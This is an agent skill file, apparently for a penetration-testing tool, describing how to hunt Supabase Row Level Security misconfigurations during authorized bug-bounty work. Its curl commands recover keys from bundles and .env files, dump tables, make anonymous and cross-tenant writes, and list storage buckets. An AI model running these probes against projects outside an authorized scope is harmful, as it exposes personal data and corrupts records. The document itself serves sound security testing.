---
name: hunt-supabase
description: 'Hunts Supabase misconfiguration on web and mobile apps — the bug is disabled or
  permissive Row Level Security (RLS), not the anon key (the anon JWT is public by design and
  meant to ship in the client). Covers Supabase credential discovery in JS bundles / source maps
  / .env (https://<ref>.supabase.co, anon JWT starting eyJ, SUPABASE_URL/SUPABASE_ANON_KEY),
  direct PostgREST table read/write with the anon key when RLS is off (/rest/v1/<table>?select=*),
  RLS organization/tenant bypass via missing org filters on UPDATE/PATCH (BOLA/CWE-639),
  unfiltered RPC functions returning global data without auth.uid() (/rest/v1/rpc/<fn>), public
  Storage buckets (list/download/upload via /storage/v1), open signUp granting an authenticated
  JWT, and leaked service_role key = full RLS bypass / admin. Use when a bundle/.env reveals a
  supabase.co URL or anon key, or to test RLS on PostgREST tables, RPC, or storage for
  unauthorized read/write. Activates for supabase.co, anon key eyJ, /rest/v1/, apikey header, RLS,
  service_role, /rpc/, /storage/v1, and Lovable.dev apps.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- supabase
- postgrest
- rls
- row-level-security
- cloud-misconfig
- baas
- anon-key
- service-role
- idor
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1530
- OWASP-A01
- OWASP-A05
- CWE-284
- CWE-639
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1530
- T1552.001
owasp:
- A01:2021-Broken-Access-Control
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-firebase
- source-leak-hunt
- api-noauth-hunt
---
# Hunt: Supabase Misconfiguration

## When to Use

Use this skill when a JS bundle, source map, or `.env` reveals a Supabase project URL
(`https://<ref>.supabase.co`) or an anon JWT (starts with `eyJ`), or the target talks to
`/rest/v1/`, `/rpc/`, or `/storage/v1`. Supabase ships the **anon key** in the client by design,
so the key is not the bug — the bug is **disabled or permissive Row Level Security (RLS)**, which
lets the anon key read or write tables directly through PostgREST. Apps scaffolded fast
(Lovable.dev and similar) frequently leave RLS off or write policies that check the user but not
the tenant.

Highest-value findings:

- **Public table via anon key** — RLS off → `/rest/v1/<table>?select=*` dumps every row. Critical.
- **RLS tenant bypass** — UPDATE/PATCH checks `auth.uid()` but not `organization_id` → cross-tenant
  read/write (BOLA, CWE-639). High/Critical.
- **Unfiltered RPC** — a `SECURITY DEFINER` function returns global data with no `auth.uid()`
  check. High.
- **Public Storage bucket** — anonymous list/download/upload via `/storage/v1`. High.
- **Open signUp** — anyone gets an authenticated JWT, widening RLS that trusts "any logged-in
  user." High.
- **Leaked `service_role` key** — bypasses RLS entirely → full DB admin. Critical.

**Authorization:** only test projects covered by an explicit, written engagement scope. RLS reads
can expose real PII and writes can corrupt production rows — prefer read probes, confirm write
access with a single benign row you then delete, and never dump or modify data beyond scope. The
anon key being public does not authorize testing an out-of-scope project, and a recovered
`service_role` key must be handled as a live credential (never logged or retained).

## Prerequisites

- `curl` + `jq` for PostgREST/Storage probes and JSON parsing.
- The target's JS bundles / source maps / `.env` to recover `SUPABASE_URL` and the anon key.
- A throwaway email for signUp tests; optionally two test accounts for tenant-bypass checks.
- The `apikey` and `Authorization: Bearer` headers (PostgREST requires both).

## The Proof Gate (read first — non-negotiable)

The finding is **RLS being off or wrong, proven by retrieved rows or a confirmed write** — not the
presence of an anon key. The anon key is expected in the client; asserting a vuln from it alone is
the classic false positive.

**NOT confirmation:**
- Recovering the anon JWT — public by design, Low/Info on its own.
- A `200` with `[]` (empty array) — RLS is doing its job; you read nothing.
- A `401`/`403` or a PostgREST error like `permission denied for table` — access is blocked.
- Listing a table name from the OpenAPI root — name disclosure ≠ data access.

**IS confirmation:**
- `/rest/v1/<table>?select=*` returns **real rows** with sensitive fields to the anon key — quote
  distinct values to prove cross-user/tenant exposure.
- A test INSERT/PATCH/DELETE with the anon key succeeds and a follow-up GET shows the change
  (then revert it).
- An RPC returns another tenant's/user's data with no auth context.
- A `service_role` key returns rows the anon key cannot — proving RLS bypass.

**Workflow:** recover the URL + anon key → enumerate tables via the PostgREST OpenAPI root → read
each table with the anon key → claim the bug only when real rows return or a write lands. An empty
array or a permission error is retracted.

## Workflow

### Step 1 — Recover the Supabase config
```bash
curl -sk "https://$TARGET" -o /tmp/index.html
grep -oP 'src="[^"]*\.js"' /tmp/index.html | cut -d'"' -f2 | while read js; do
  curl -sk "https://$TARGET$js" -o "/tmp/$(basename "$js")"
done
grep -rPon 'https://[a-z0-9]{20}\.supabase\.co' /tmp/*.js | sort -u
grep -rPon 'eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}' /tmp/*.js | sort -u   # JWTs
grep -i 'SUPABASE' /tmp/index.html
curl -sk "https://$TARGET/.env" | grep -i SUPABASE
# Decode the JWT 'role' claim — anon vs (dangerous) service_role
echo "<JWT>" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq .role
```

### Step 2 — Enumerate tables (PostgREST OpenAPI root)
```bash
URL="https://<ref>.supabase.co"; ANON="eyJ...anon..."
curl -sk "$URL/rest/v1/" -H "apikey: $ANON" | jq '.definitions | keys'   # exposed tables
```

### Step 3 — Read each table with the anon key (RLS test)
```bash
for t in users profiles orders messages organizations; do
  echo -n "$t: "
  curl -sk "$URL/rest/v1/$t?select=*&limit=3" \
    -H "apikey: $ANON" -H "Authorization: Bearer $ANON" | jq -c '.[0] // .message // "empty"'
done
# Real rows returned with anon key = RLS disabled/permissive (Critical for sensitive tables)
```

### Step 4 — Write test (RLS write policy)
```bash
# INSERT — succeeds only if an INSERT policy is missing/permissive; delete the row after
curl -sk -X POST "$URL/rest/v1/messages" \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  -H "Content-Type: application/json" -H "Prefer: return=representation" \
  -d '{"body":"scope-test"}'
# DELETE your test row
curl -sk -X DELETE "$URL/rest/v1/messages?body=eq.scope-test" \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON"
```

### Step 5 — RLS tenant / object bypass (BOLA)
```bash
# Many policies check the user but forget the org filter. Try to read/patch another tenant's row.
curl -sk "$URL/rest/v1/invoices?select=*&organization_id=eq.<OTHER_ORG_UUID>" \
  -H "apikey: $ANON" -H "Authorization: Bearer $USER_A_JWT"
curl -sk -X PATCH "$URL/rest/v1/invoices?id=eq.<OTHER_ORG_ROW>" \
  -H "apikey: $ANON" -H "Authorization: Bearer $USER_A_JWT" \
  -H "Content-Type: application/json" -d '{"status":"scope-test"}'
# Returning/altering org B's data with A's token = cross-tenant RLS bypass (CWE-639)
```

### Step 6 — RPC functions
```bash
# SECURITY DEFINER functions can leak global data if they skip auth.uid()
curl -sk "$URL/rest/v1/" -H "apikey: $ANON" | jq '.paths | keys | map(select(startswith("/rpc/")))'
curl -sk -X POST "$URL/rest/v1/rpc/<fn_name>" \
  -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  -H "Content-Type: application/json" -d '{}'
```

### Step 7 — Storage buckets
```bash
curl -sk -X POST "$URL/storage/v1/bucket/list" -H "apikey: $ANON" -H "Authorization: Bearer $ANON" -d '{}'
curl -sk "$URL/storage/v1/object/list/<bucket>" -H "apikey: $ANON" -H "Authorization: Bearer $ANON" \
  -H "Content-Type: application/json" -d '{"prefix":"","limit":100}'
curl -sk "$URL/storage/v1/object/public/<bucket>/<path>" -o /tmp/obj   # public download
```

### Step 8 — Auth surface
```bash
# Open signUp grants an authenticated JWT (widens "any logged-in user" RLS)
curl -sk -X POST "$URL/auth/v1/signup" -H "apikey: $ANON" -H "Content-Type: application/json" \
  -d '{"email":"throwaway@example.com","password":"Passw0rd!23"}'
# Re-run Step 3 with the returned access_token to test authenticated-only RLS
```

### Step 9 — service_role (if leaked) and chain
A leaked `service_role` JWT (check the decoded `role` claim) bypasses RLS entirely — read any
table, then quantify the gap vs the anon key. Chain: anon table dump → PII breach; tenant bypass →
cross-customer compromise; service_role → full DB admin. Document each with retrieved rows.

## Payload / Endpoint Reference

| Surface | Probe | Misconfig signal |
|---------|-------|------------------|
| Table read | `GET /rest/v1/<table>?select=*` + `apikey`/Bearer anon | real rows returned |
| Table write | `POST/PATCH/DELETE /rest/v1/<table>` | 200 + change readable back |
| Tenant bypass | filter/patch `organization_id`/`id` of another tenant with user A's JWT | B's data returned/altered |
| RPC | `POST /rest/v1/rpc/<fn>` with anon | global/other-user data, no auth context |
| Storage list | `POST /storage/v1/object/list/<bucket>` | file objects returned |
| Open signUp | `POST /auth/v1/signup` | 200 + access_token |
| service_role | decoded JWT `role: service_role` | full RLS bypass |
| Table enum | `GET /rest/v1/` (OpenAPI) | `definitions` lists tables (name disclosure only) |

PostgREST requires **both** the `apikey:` header and `Authorization: Bearer`. Dorks:
`site:target.com supabase.co`, `"supabase" "anon" filetype:js`, `SUPABASE_URL .env`.

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a finding from a public key:

1. **What can the attacker do now?** Show retrieved real rows (named sensitive fields), a confirmed
   write/delete, or cross-tenant data with another user's token — not a recovered anon key, an
   empty array, or a `permission denied` error.
2. **What does the victim lose?** Mass PII (table dump), data integrity (anon write), cross-customer
   compromise (tenant bypass), or full DB control (service_role). Grade by what actually returned;
   a table name with no readable rows is Low/Info.
3. **Reproducible in 10 minutes from scratch?** One `curl` with the public anon key reproduces the
   read, the rows are unmistakable, and a second person follows the steps to the same data.

## Key Concepts

| Term | Definition |
|------|-----------|
| **RLS** | Row Level Security — Postgres per-row policy; the actual access control. Off/wrong = the bug |
| **anon key** | Public anon JWT shipped in the client by design — not a secret, not the finding alone |
| **PostgREST** | The `/rest/v1/` auto-API over Postgres; respects RLS, so RLS is the only gate |
| **service_role** | A privileged JWT that **bypasses** RLS — a real secret; never belongs in a client |
| **Tenant bypass** | RLS that checks the user but not the org/tenant → cross-customer access (CWE-639) |
| **SECURITY DEFINER RPC** | A function running with definer rights; leaks data if it skips `auth.uid()` |

## Tools & Systems

- **curl + jq** — PostgREST table/RPC/storage probes and JSON parsing
- **JWT decode** (`base64 -d` the middle segment) — distinguish anon vs service_role `role` claim
- **PostgREST OpenAPI root** (`/rest/v1/`) — table and RPC enumeration
- **JS/source-map grep** — recovers `SUPABASE_URL` and the anon key

## Common Pitfalls

- **Reporting the anon key as the vuln.** It is public by design — the bug is RLS. Require
  retrieved rows or a confirmed write.
- **Treating a 200 `[]` as access.** An empty array means RLS blocked you — read the body.
- **Stopping at table enumeration.** The OpenAPI root lists table *names*; that is disclosure, not
  data access — read the rows.
- **Missing the `apikey` header.** PostgREST needs both `apikey` and `Authorization: Bearer` — a
  401 may just be a missing header, not a closed policy.
- **Ignoring tenant bypass.** RLS can be "on" yet omit the org filter — always test cross-tenant
  read/write with a second account, not just anon.
- **Mishandling a service_role key.** It is a live admin credential — confirm impact minimally,
  never log or retain it.

## Related Skills & Chains

- **hunt-firebase** — the same BaaS pattern on Google's stack: client-shipped key + misconfigured
  rules → direct data access; mirror this skill's proof discipline.
- **source-leak-hunt** — leaked `.env`/source maps are the primary source of `SUPABASE_URL`, the
  anon key, and (critically) a leaked `service_role` key.
- **api-noauth-hunt** — Supabase RLS gaps are a BaaS instance of BOLA/broken-auth; the tenant-bypass
  and "real-data-not-200" checks are shared.
- Pairs with Hannibal's JS-secret and dork tooling: dorks surface `supabase.co` URLs and anon keys;
  this skill confirms whether the RLS behind them is open.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The source endpoint returned only a summary, so this
skill was authored from established, accurate Supabase/PostgREST/RLS methodology; see the source
repo for the original report citations.*
